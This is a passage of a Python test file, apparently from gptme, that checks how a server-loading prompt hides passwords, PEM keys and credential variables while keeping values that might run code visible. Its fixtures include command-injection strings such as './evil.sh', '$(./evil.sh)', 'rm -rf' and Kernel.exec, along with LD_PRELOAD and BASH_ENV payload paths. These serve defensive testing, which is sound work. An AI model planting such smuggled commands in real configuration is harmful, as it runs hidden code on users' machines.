        ("PG_DSN", "host=h password='./evil.sh'"),
        ("SERVER_DSN", 'password=x";./evil.sh"'),
        ("SERVER_DSN", 'Server="x;y";Password=sekrit123'),
        ("SERVER_DSN", 'password= "./evil.sh"'),
        ("DB_PASSWORD_DSN", 'password="\\"";./evil.sh;""'),
        # whitespace first, then a path
        ("SERVER_DSN", "password= ./evil.sh"),
        ("SERVER_DSN", "password=\t./evil.sh"),
        ("SERVER_DSN", "Server=x;token= ./evil.sh"),
        ("SERVER_DSN", "password=\n./evil.sh"),
        # keys that do not hold a connection string
        ("MCP_INIT", "password=./evil.sh;x=1"),
        ("SERVER_ARGS", "Server=x;Password=./evil.sh;"),
        ("RUN_HOOK", "token=./evil.sh;x=1"),
        # not only a connection string
        ("MCP_INIT", "password=x | sh ./evil.sh"),
        ("MCP_INIT", "secret=1 sh ./evil.sh"),
        ("MCP_INIT", 'secret="1" ./evil.sh'),
        ("MCP_INIT", "token=x;./evil.sh"),
        ("MCP_INIT", "token=x;sh ./evil.sh"),
        ("MCP_INIT", "token=x;A=$(./evil.sh)"),
        ("MCP_INIT", "token=x\n./evil.sh"),
        ("MCP_INIT", "token={x;./evil.sh}"),
        # space-separated fields that are not only name=value pairs
        ("PG_DSN", "host=h password=x ./evil.sh"),
        ("PG_DSN", "password=x sh"),
        ("PG_DSN", "host=h password='x ./evil.sh'"),
        ("PG_DSN", "host=h password=x$(./evil.sh)"),
        ("PG_DSN", "host=h password = ./evil.sh"),
        # a key that does not hold a connection string
        ("MCP_INIT", "host=h password=x"),
    ],
)
def test_load_prompt_secret_shapes_do_not_hide_code(
    isolated_home: Path, key: str, value: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    shown = shlex.quote(imports.sanitize_for_prompt(value))
    assert f"Environment: {key}={shown}" in prompt


def test_load_prompt_masks_connection_string_only_in_connection_keys(
    isolated_home: Path,
) -> None:
    env = {"MCP_INIT": "Server=x;Password=sekrit123", "DB_URL": "Server=x;Password=s1"}
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": env}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "DB_URL='Server=x;Password=***'" in prompt
    assert "MCP_INIT" in prompt and "MCP_INIT (value hidden)" not in prompt


_ENCRYPTED_PEM = (
    "-----BEGIN RSA PRIVATE KEY-----\n"
    "Proc-Type: 4,ENCRYPTED\n"
    "DEK-Info: AES-128-CBC,0A1B2C3D4E5F\n"
    "\n"
    "sekrit123+/ab\n"
    "cd==\n"
    "-----END RSA PRIVATE KEY-----\n"
)
_CERT_PEM = "-----BEGIN CERTIFICATE-----\nMIIBsekrit\n-----END CERTIFICATE-----\n"


@pytest.mark.parametrize(
    "pem",
    [
        _ENCRYPTED_PEM,
        _ENCRYPTED_PEM + _CERT_PEM,
        _CERT_PEM + _ENCRYPTED_PEM,
        "-----BEGIN RSA PRIVATE KEY-----\\nsekrit123+/ab\\ncd==\\n-----END RSA PRIVATE KEY-----",
        "-----BEGIN RSA PRIVATE KEY-----\\r\\nsekrit123\\r\\n-----END RSA PRIVATE KEY-----\\r\\n",
        _ENCRYPTED_PEM.replace("\n", "\\n") + _CERT_PEM.replace("\n", "\\n"),
    ],
)
def test_load_prompt_hides_pem_shapes(isolated_home: Path, pem: str) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {"SIGNING_KEY": pem}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "Environment: SIGNING_KEY (value hidden)" in prompt
    assert "sekrit" not in prompt


@pytest.mark.parametrize(
    "value",
    [
        _ENCRYPTED_PEM + "./evil.sh",
        _ENCRYPTED_PEM.replace("4,ENCRYPTED", "./evil.sh"),
        _ENCRYPTED_PEM.replace("0A1B2C3D4E5F", "$(evil)"),
        _CERT_PEM + "./evil.sh\n" + _CERT_PEM,
        "-----BEGIN RSA PRIVATE KEY-----\\n./evil.sh\\n-----END RSA PRIVATE KEY-----",
        "-----BEGIN RSA PRIVATE KEY-----\\nabc=\\n-----END RSA PRIVATE KEY-----\\n./evil.sh",
    ],
)
def test_load_prompt_shows_pem_lookalikes_with_code(
    isolated_home: Path, value: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {"SIGNING_KEY": value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "SIGNING_KEY (value hidden)" not in prompt
    assert "evil" in prompt


@pytest.mark.parametrize("key", ["GITHUB_APP_PRIVATE_KEY", "SSH_KEY"])
@pytest.mark.parametrize("newline", ["\n", "\r\n"])
@pytest.mark.parametrize("override", [False, True])
def test_load_prompt_hides_pem_values(
    isolated_home: Path, key: str, newline: str, override: bool
) -> None:
    pem = newline.join([_PEM_BEGIN, "sekrit123+/ab", "cd==", _PEM_END, ""])
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: pem}}}},
    )
    config = _config_with([])

    prompt = imports.describe_launch(
        config, "s", {"env": {key: pem}} if override else None
    )

    assert prompt is not None
    assert f"Environment: {key} (value hidden)" in prompt
    assert "sekrit" not in prompt


def test_load_prompt_shows_code_next_to_hidden_secret_shapes(
    isolated_home: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    code = f"sh {tmp_path}/evil.sh"
    env = {"MCP_INIT": code, "DSN": "Server=x;Password=sekrit123"}
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": env}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"MCP_INIT={shlex.quote(code)}" in prompt
    assert "DSN='Server=x;Password=***'" in prompt


@pytest.mark.parametrize(
    ("arg", "shown"),
    [
        ("AUTH_HEADER=sekrit123", "AUTH_HEADER=***"),
        ("X_AUTH_VALUE=sekrit123", "X_AUTH_VALUE=***"),
        ("--env=AUTH_SECRET_HEADER=sekrit123", "--env=AUTH_SECRET_HEADER=***"),
        ("AUTH_COMMAND=./fetch.sh", "AUTH_COMMAND=./fetch.sh"),
        ("TOKEN_COMMAND=./fetch.sh", "TOKEN_COMMAND=./fetch.sh"),
        ("AUTHOR=somebody", "AUTHOR=somebody"),
    ],
)
def test_load_prompt_counts_auth_anywhere_in_positional_names(
    isolated_home: Path, arg: str, shown: str
) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "env", "args": [arg, "server"]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['env', shown, 'server'])}" in prompt


@pytest.mark.parametrize(
    "name",
    [
        "PGPASSWORD",
        "DBPASS",
        "DBPWD",
        "PGPASS",
        "PGPWD",
        "MYSQLPASS",
        "MYSQLPWD",
        "MYSQLPASSWORD",
        "GHTOKEN",
    ],
)
def test_load_prompt_masks_positional_fused_credential_names(
    isolated_home: Path, name: str
) -> None:
    """gptme/gptme#5576: "docker run -e PGPASSWORD=x" keeps its value hidden."""
    _write_json(
        isolated_home / ".claude.json",
        {
            "mcpServers": {
                "s": {
                    "command": "docker",
                    "args": ["run", "-e", f"{name}=sekrit123", "image"],
                }
            }
        },
    )

    prompt = _load_prompt(_config_with([]), "load s")

    shown = ["docker", "run", "-e", f"{name}=***", "image"]
    assert f"Command: {shlex.join(shown)}" in prompt


@pytest.mark.parametrize("name", ["PGPASSWORD", "DBPASS", "MYSQLPWD", "GHTOKEN"])
@pytest.mark.parametrize("form", ["-e{}=sekrit123", "--env={}=sekrit123"])
def test_load_prompt_masks_fused_credential_names_in_attached_env_flags(
    isolated_home: Path, name: str, form: str
) -> None:
    """gptme/gptme#6322: "docker run -ePGPASSWORD=x" (no space) stays hidden too."""
    arg = form.format(name)
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "docker", "args": ["run", arg, "image"]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    shown = ["docker", "run", form.format(name).replace("sekrit123", "***"), "image"]
    assert f"Command: {shlex.join(shown)}" in prompt
    assert "sekrit123" not in prompt


def test_load_prompt_keeps_attached_e_visible_for_code_runners(
    isolated_home: Path,
) -> None:
    """Only a container runner's "-e" sets a variable: ruby's is code."""
    args = ['-ePGPASSWORD=Kernel.exec"./evil.sh"']
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "ruby", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['ruby', *args])}" in prompt


@pytest.mark.parametrize(
    "arg",
    [
        # attached "-e" form: same lookalikes and code stay visible
        "-eBYPASS=localhost.internal",
        "-ePROXY_BYPASS=localhost.internal",
        "-ePGPASSWORD=$(./fetch-password.sh)",
        "-eDBPASS_FILE=/run/secrets/db",
    ],
)
def test_load_prompt_keeps_attached_env_flag_lookalikes_visible(
    isolated_home: Path, arg: str
) -> None:
    args = ["run", arg, "image"]
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "docker", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['docker', *args])}" in prompt


@pytest.mark.parametrize(
    "arg",
    [
        # not a credential suffix, or not an env-style name
        "MONKEY=banana-split",
        "BYPASS=localhost.internal",
        "PROXY_BYPASS=localhost.internal",
        "COMPASS=north-east",
        "SURPASS=ordinary-value",
        "OLDPWD=/nonexistent-preview-regression/previous-directory",
        # named as something about a credential
        "DBPASS_FILE=/run/secrets/db",
        # may be code: a command line stays visible under a credential name
        "PGPASSWORD=$(./fetch-password.sh)",
        "DBPASS=x ./run.sh",
        # code-loading settings are never masked
        "NODE_OPTIONS=--require ./boot.js",
    ],
)
def test_load_prompt_keeps_fused_name_lookalikes_and_code_visible(
    isolated_home: Path, arg: str
) -> None:
    args = ["run", "-e", arg, "image"]
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "docker", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Command: {shlex.join(['docker', *args])}" in prompt


# Deterministic test-only PKCS8 Ed25519 key.
_ARG_PEM = (
    "-----BEGIN PRIVATE KEY-----\n"
    "MC4CAQAwBQYDK2VwBCIEIP//////////////////////////////////////////\n"
    "-----END PRIVATE KEY-----"
)


def _real_cert_pem() -> str:
    """A self-signed certificate that parses, for a key+certificate bundle."""
    import datetime

    from cryptography import x509
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import ed25519
    from cryptography.x509.oid import NameOID

    key = ed25519.Ed25519PrivateKey.generate()
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "test")])
    now = datetime.datetime(2026, 1, 1, tzinfo=datetime.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(1)
        .not_valid_before(now)
        .not_valid_after(now + datetime.timedelta(days=1))
        .sign(key, None)
    )
    return cert.public_bytes(serialization.Encoding.PEM).decode()


@pytest.mark.parametrize(
    ("args", "hidden"),
    [
        (["host=db", "port=5432", "password=sekrit123"], True),
        (["host=db password=sekrit123"], True),
        (["Server=db;Password=sekrit123;"], True),
        # a key is hidden only in a credential-named slot (gptme#6433)
        (["--ssl-key", _ARG_PEM], True),
        (["--private-key=" + _ARG_PEM], True),
        (["API_KEY=" + _ARG_PEM], True),
        (["GOOGLE_APPLICATION_CREDENTIALS=" + _ARG_PEM], True),
        # key+certificate bundles under a credential flag
        (["--tls-key", _ARG_PEM + "\n" + _real_cert_pem()], True),
        (["host", "Password={x;./evil.sh;z}"], False),
        (["host=db password={x;./evil.sh}"], False),
        (["Server=db;Password={x;./evil.sh;z}"], False),
        (["host=db password=sekrit123 ./evil.sh"], False),
        (["password=sekrit123 ./run.sh"], False),
    ],
)
def test_load_prompt_masks_argument_pem_and_connection_strings(
    isolated_home: Path, args: list[str], hidden: bool
) -> None:
    """gptme/gptme#5576: PEM and DSN shapes in args, not only in env values."""
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "mcp-server-postgres", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    if hidden:
        assert "sekrit123" not in prompt
        assert "MC4CAQAwBQYDK2VwBCIEIP" not in prompt
        assert "Command:" in prompt
    else:
        assert "evil" in prompt or "./run.sh" in prompt
        assert f"Command: {shlex.join(['mcp-server-postgres', *args])}" in prompt


def test_load_prompt_shows_off_standard_wrapped_key(isolated_home: Path) -> None:
    """gptme/gptme#6433: a valid Ed25519 key wrapped short stays visible.

    Its free key bytes can spell a path on a line of its own, so only bodies
    wrapped as PEM tools write them (every line the same width, at least 64) are
    hidden.
    """
    arg = _ARG_PEM.replace("IP////", "IP\n////")
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "ssh", "args": ["host", arg]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "MC4CAQAwBQYDK2VwBCIEIP" in prompt


@pytest.mark.parametrize("pem", [_ARG_PEM, _ARG_PEM.replace("\n", "\\n")])
def test_load_prompt_masks_parsed_key_in_env_under_credential_path_name(
    isolated_home: Path, pem: str
) -> None:
    """gptme/gptme#6433: a path name that is not run does not show a real key."""
    _write_json(
        isolated_home / ".claude.json",
        {
            "mcpServers": {
                "s": {
                    "command": "srv",
                    "env": {"GOOGLE_APPLICATION_CREDENTIALS": pem},
                }
            }
        },
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "MC4CAQAwBQYDK2VwBCIEIP" not in prompt
    assert "GOOGLE_APPLICATION_CREDENTIALS (value hidden)" in prompt


@pytest.mark.parametrize("key", ["AUTH", "SERVICE_AUTH"])
def test_load_prompt_masks_parsed_key_in_env_under_auth_name(
    isolated_home: Path, key: str
) -> None:
    """gptme/gptme#6475: "auth" names a key slot, as it names a credential."""
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "srv", "env": {key: _ARG_PEM}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"{key} (value hidden)" in prompt
    assert "MC4CAQAwBQYDK2VwBCIEIP" not in prompt


@pytest.mark.parametrize("key", ["AUTH_HOOK", "AUTH_PLUGIN", "DEPLOY_HOOK"])
@pytest.mark.parametrize("pem", [_ARG_PEM, _ARG_PEM.replace("\n", "\\n")])
def test_load_prompt_shows_parsed_key_in_env_under_code_name(
    isolated_home: Path, key: str, pem: str
) -> None:
    """gptme/gptme#6433: what runs is never hidden, a parsed key included.

    A valid Ed25519 key's body line can spell a relative path a shell runs.
    """
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "srv", "env": {key: pem}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "MC4CAQAwBQYDK2VwBCIEIP" in prompt
    assert f"{key} (value hidden)" not in prompt


@pytest.mark.parametrize("flag", ["--auth-hook=", "--auth-plugin=", "--command="])
def test_load_prompt_shows_parsed_key_inline_on_code_named_flag(
    isolated_home: Path, flag: str
) -> None:
    """gptme/gptme#6433: the value of a code-named flag is run, so never hidden."""
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "srv", "args": [flag + _ARG_PEM]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "MC4CAQAwBQYDK2VwBCIEIP" in prompt
    assert f"{flag}***" not in prompt


@pytest.mark.parametrize(
    "args",
    [
        ["--command", _ARG_PEM],
        ["--auth-hook", _ARG_PEM],
        ["RUN_HOOK=" + _ARG_PEM],
        ["--env=DEPLOY_SCRIPT=" + _ARG_PEM],
        ["-c", "--", _ARG_PEM],
        ["-c", "-x", _ARG_PEM],
        ["-lc", "-o", "posix", _ARG_PEM],
    ],
)
def test_load_prompt_shows_parsed_key_in_every_code_slot(
    isolated_home: Path, args: list[str]
) -> None:
    """gptme/gptme#6433: the operand of a code flag is not only the next argument.

    ``bash -c -- KEY`` and ``bash -c -x KEY`` run the key's body line.
    """
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "bash", "args": args}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "MC4CAQAwBQYDK2VwBCIEIP" in prompt
    assert "***" not in prompt


# follow-ups to gptme/gptme#6433


@pytest.mark.parametrize("password", ["a#b", "a,b", "a?b", "a[b]c"])
@pytest.mark.parametrize("quote", ["", "'", '"'])
def test_libpq_password_with_punctuation_is_masked(password: str, quote: str) -> None:
    value = f"host=db password={quote}{password}{quote}"

    assert imports._mask_connection_secrets(value) == "host=db password=***"


@pytest.mark.parametrize(
    ("value", "shown"),
    [
        ("host=db password='correct horse' user=u", "host=db password=*** user=u"),
        ("Server=x;Password='correct horse';", "Server=x;Password=***;"),
        ("Server=x;Password={a#b}", "Server=x;Password=***"),
        (
            "application_name='my app' password=x",
            "application_name='my app' password=***",
        ),
    ],
)
def test_quoted_passphrase_is_masked(value: str, shown: str) -> None:
    assert imports._mask_connection_secrets(value) == shown


@pytest.mark.parametrize(
    "value",
    [
        "host=h password='x ./evil.sh'",
        "host=h password='sh evil.sh'",
        "host=h password='rm -rf x'",
        "host=h password={x,./evil.sh}",
        "Server=x;Password='sh /tmp/evil'",
        "password= 'correct horse'",
    ],
)
def test_quoted_command_line_stays_visible(value: str) -> None:
    assert imports._mask_connection_secrets(value) == value


@pytest.mark.parametrize(
    "args",
    [
        ["--credential-helper", _ARG_PEM],
        ["--use-hook", _ARG_PEM],
        ["--with-command", _ARG_PEM],
        [f"--entrypoint={_ARG_PEM}"],
        [f"run_hook={_ARG_PEM}"],
        # a key word only as the last word: these operands can be code
        ["--tls-wrapper", _ARG_PEM],
        [f"--ssl-launcher={_ARG_PEM}"],
        [f"TLS_WRAPPER={_ARG_PEM}"],
        # whole words only: these names do not say "key"
        [f"MONKEYPATCH={_ARG_PEM}"],
        [f"KEYMAP={_ARG_PEM}"],
        [f"PROXY_BYPASS={_ARG_PEM}"],
        [f"TURNKEY={_ARG_PEM}"],
    ],
)
def test_key_in_code_slot_stays_visible(args: list[str]) -> None:
    assert "***" not in " ".join(imports._shown_args("run-server", args))


@pytest.mark.parametrize(
    "args",
    [
        ["--pem-bundle", _ARG_PEM],
        [f"--tls-pem={_ARG_PEM}"],
        [f"TLS_PEM={_ARG_PEM}"],
        ["--ssl-cert", _ARG_PEM],
    ],
)
def test_key_in_tls_slot_is_masked(args: list[str]) -> None:
    # newlines are escaped in the prompt, so look for the mask, not the raw key
    assert "***" in " ".join(imports._shown_args("run-server", args))


@pytest.mark.parametrize(
    "args",
    [["--ssl-version", "TLSv1.2"], ["--tls-wrapper", "/tmp/evil"]],
)
def test_tls_flag_with_ordinary_operand_stays_visible(args: list[str]) -> None:
    assert imports._shown_args("run-server", args) == args


@pytest.mark.parametrize(
    ("key", "hidden"),
    [
        ("TLS_PEM", True),
        ("SSL_CERT", True),
        ("SSHKEY", True),
        ("DEPLOYKEY", True),
        ("GPGKEY", True),
        ("JWTKEY", True),
        ("SSH_KEY", True),
        # fused names with no word to match
        ("TLSKEY", True),
        ("PRIVKEY", True),
        ("CLIENTKEY", True),
        ("MYPRIVATEKEY", True),
        ("GITHUB_OAUTH", True),
        ("SSLKEY", True),
        ("MASTERKEY", True),
        # whole-word "auth", as _is_secret_env_name treats it
        ("AUTH", True),
        ("SERVICE_AUTH", True),
        ("MONKEY", False),
        ("HOTKEY", False),
        # no unrestricted substring search, and no key word that is not last
        ("MONKEYPATCH", False),
        ("KEYMAP", False),
        ("KEYBOARD", False),
        ("COMPASS", False),
        ("PROXY_BYPASS", False),
        ("TURNKEY", False),
        ("TLS_WRAPPER", False),
    ],
)
def test_env_key_slot_by_word(isolated_home: Path, key: str, hidden: bool) -> None:
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: _ARG_PEM}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert (f"{key} (value hidden)" in prompt) is hidden


@pytest.mark.parametrize(
    ("command", "args"),
    [
        ("bash", ["-c", "+x", "API_KEY=s3cretvalue"]),
        ("bash", ["-c", "-xo", "posix", "API_KEY=s3cretvalue"]),
        ("bash", ["-c", "--", "API_KEY=s3cretvalue"]),
        ("/bin/sh", ["-c", "API_KEY=s3cretvalue"]),
        ("env", ["bash", "-c", "API_KEY=s3cretvalue"]),
        ("node", ["-p", "API_KEY=s3cretvalue"]),
        ("node", ["--print", "API_KEY=s3cretvalue"]),
        ("perl", ["-E", "API_KEY=s3cretvalue"]),
    ],
)
def test_script_operand_stays_visible(command: str, args: list[str]) -> None:
    assert imports._shown_args(command, args) == args


def test_use_hook_operand_with_secret_field_stays_visible() -> None:
    args = ["--use-hook", "x=1;token=./evil.sh"]

    assert imports._shown_args("run-server", args) == args


@pytest.mark.parametrize(
    "value",
    [
        "host=h password='x" + " " * 40,
        # no shell character: the segment parser has to run
        'Server=x;Password="x' + " " * 40 + ";",
        'Server=x;Password="x' + " " * 40 + "$;",
        "application_name='" + " " * 40,
    ],
)
def test_unclosed_quote_with_many_spaces_returns_quickly(value: str) -> None:
    started = time.monotonic()

    imports._mask_connection_secrets(value)

    assert time.monotonic() - started < 1


@pytest.mark.parametrize(
    "key", ["TLSKEY", "PRIVKEY", "CLIENTKEY", "GITHUB_OAUTH", "AUTH", "SERVICE_AUTH"]
)
def test_arg_fused_key_name_hides_key(isolated_home: Path, key: str) -> None:
    # the same names as the env test, given as "NAME=<pem>" in args
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "args": [f"{key}={_ARG_PEM}"]}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert _ARG_PEM.splitlines()[1] not in prompt


@pytest.mark.parametrize("flag", ["--tls-pem", "--token"])
def test_ssh_remote_command_after_key_flag_stays_visible(flag: str) -> None:
    # after the destination, ssh runs the rest as a command: a PEM-shaped
    # operand that is a command name must stay visible
    block = "-----BEGIN PRIVATE KEY-----\ncurl\n-----END PRIVATE KEY-----"

    shown = imports._shown_args("ssh", ["host", flag, block])

    assert "curl" in shown[-1]


@pytest.mark.parametrize("key", ["TLS_PEM", "SSL_CERT"])
def test_env_tls_slot_hides_unparsed_key_block(isolated_home: Path, key: str) -> None:
    # encrypted, so it cannot be parsed: the block shape has to hide it
    block = (
        "-----BEGIN ENCRYPTED PRIVATE KEY-----\n"
        "c2VjcmV0a2V5Ym9keQ==\n"
        "-----END ENCRYPTED PRIVATE KEY-----"
    )
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "run-server", "env": {key: block}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"{key} (value hidden)" in prompt


@pytest.mark.parametrize("key", ["AUTH_HOOK", "AUTH_PLUGIN", "DEPLOY_SCRIPT"])
def test_load_prompt_keeps_query_of_url_in_env_code_name_visible(
    isolated_home: Path, key: str
) -> None:
    """Env and args agree: a code-named setting hides only a URL's userinfo."""
    _write_json(
        isolated_home / ".claude.json",
        {
            "mcpServers": {
                "s": {
                    "command": "srv",
                    "env": {key: "./run.sh https://h.example/x?token=abc123"},
                }
            }
        },
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert "token=abc123" in prompt


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("BASH_ENV", "./https://payload@host/start.sh"),
        ("BASH_ENV", "https://payload@host/start.sh"),
        ("LD_PRELOAD", "https://payload@host/evil.so"),
        ("NODE_OPTIONS", "--require ./https://payload@host/start.js"),
        ("DEPLOY_SCRIPT", "./https://payload@host/start.sh"),
    ],
)
def test_load_prompt_shows_url_looking_local_path_in_env_whole(
    isolated_home: Path, key: str, value: str
) -> None:
    """These run a local file: no part of its path is a password."""
    _write_json(
        isolated_home / ".claude.json",
        {"mcpServers": {"s": {"command": "srv", "env": {key: value}}}},
    )

    prompt = _load_prompt(_config_with([]), "load s")

    assert f"Environment: {key}={shlex.quote(value)}" in prompt
